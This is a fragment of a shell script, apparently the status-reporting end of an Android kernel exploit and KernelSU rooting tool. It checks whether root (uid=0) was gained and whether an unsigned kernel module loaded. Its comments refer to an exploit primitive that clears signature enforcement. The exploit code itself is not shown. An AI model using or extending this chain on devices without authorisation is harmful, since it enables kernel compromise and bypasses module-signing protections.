    case "$KRES" in
      *"=OK"*) echo "EK53361_RESULT=OK ok=1 uid=0 ksud=1 root=1 $MGRX what=root_caps+ksu"; echo "[+] ksu ready"; exit 0 ;;
    esac
    # 9.508: post.sh 的装载前置判定已经把原因写进 KSU_RESULT=... why=xxx；原样翻成 R7，
    #   让 App 显示具体是“签名强制/ lockdown”而不是笼统的 ksud_not_loaded。
    KWHY=$(printf '%s' "$KRES" | sed -n 's/.*why=\([a-z0-9_]*\).*/\1/p')
    case "$KWHY" in
      ko_missing)
        echo "EK53361_RESULT=R10 ok=0 why=ko_missing"
        echo "EK53361_KO_VERDICT=ko_missing"
        echo "[!] 管理器 .so 里没抽到本机 KMI（$(uname -r)）的 ko（引擎 extractko 失败或产物为空），本轮没装模块。"
        echo "[!] uid=0 已经拿到；换一个自带该 KMI ko 的管理器版本再跑（9.680 起 ko 只从管理器内抽）。"
        exit 7 ;;
      ko_kmi_mismatch)
        echo "EK53361_RESULT=R10 ok=0 why=ko_kmi_mismatch"
        echo "EK53361_KO_VERDICT=ko_kmi_mismatch"
        echo "[!] 管理器 .so 里那颗 ko 的主.次 与本机内核（$(uname -r)）不符（见 EK53361_KO_MGR_REJECT），本轮没装模块。"
        echo "[!] uid=0 已经拿到；等一个匹配本机 KMI 的管理器版本再跑。"
        exit 7 ;;
      payload_tampered)
        echo "EK53361_RESULT=R13 ok=0 why=payload_tampered"
        echo "EK53361_TAMPER_VERDICT=payload_tampered"
        echo "[!] $D 里待 exec 的字节与本轮下发的不一致（或 pin 参数错位），已按 fail-closed 拒跑 —— 这不是内核拒绝。"
        echo "[!] uid=0 已经拿到；清空 $D 再推一次即可重试。"
        exit 13 ;;
      kmi_unknown)
        echo "EK53361_RESULT=R10 ok=0 why=kmi_unknown"
        echo "EK53361_KO_VERDICT=kmi_unknown"
        echo "[!] uname -r 没有 androidN 段、ro.build.version.sdk 也拿不到，无法确定 KMI，未装模块。"
        exit 7 ;;
      sig_force*|lockdown_module_sig|sig_rejected_by_kernel|sig_primitive_failed)
        echo "EK53361_RESULT=R7 ok=0 why=$KWHY"
        echo "EK53361_SIGN_VERDICT=$KWHY"
        echo "[!] 装载前置判定：sig_enforce/lockdown 这一关就停了（$KWHY），未签名 ko 进不去。"
        echo "[!] sig_primitive_failed = 原语没把 sig_enforce 清零（或 profile 没带锚点）：换重签 ko，或只用 uid0。"
        echo "[!] uid=0 已经拿到（credchild 自证），只是 KSU 模块装不上：重签 ko / 刷内置 KSU 内核 / 只用 uid0。"
        exit 7 ;;
    esac
    # 9.533：模块名按 profile 的 ksu_module_name（缺省 kernelsu），不再写死
    KON=$(sed -n 's/^ksu_module_name=//p' "$P" 2>/dev/null | head -n 1)
    [ -n "$KON" ] || KON=kernelsu
    case "$KON" in *.ko) KON=${KON%.ko} ;; esac
    # 9.7xx（审查 G1-03）：与 post.sh 同口径 —— profile 可写，模块名只接受 [A-Za-z0-9_]。
    case "$KON" in
      *[!A-Za-z0-9_]*) echo "EK53361_KON_REJECT=$KON (not [A-Za-z0-9_]; falling back to kernelsu)"; KON=kernelsu ;;
    esac
    MOD=$(awk '{print $1}' /proc/modules 2>/dev/null | grep -Fxc -- "$KON")
    [ -n "$MOD" ] || MOD=0
    SYS=$(ls -d "/sys/module/$KON" /sys/module/ksu 2>/dev/null | wc -l)
    [ "${SYS:-0}" -gt "${MOD:-0}" ] 2>/dev/null && MOD=$SYS
    echo "EK53361_MODULE_COUNT=$MOD"
    if [ "${MOD:-0}" -gt 0 ] 2>/dev/null; then
      echo "EK53361_RESULT=OK ok=1 uid=0 ksud=1 root=0 $MGRX what=module_live"
      echo "[+] ksu ready"
      exit 0
    fi
    echo "EK53361_RESULT=R6 ok=0 why=ksud_not_loaded"
    exit 1
  fi
  echo "EK53361_RESULT=R4 ok=0 why=child_not_uid0"
  exit 1
fi
echo "EK53361_RESULT=R5 ok=0 why=${R5WHY:-no_child_report}"
exit 1
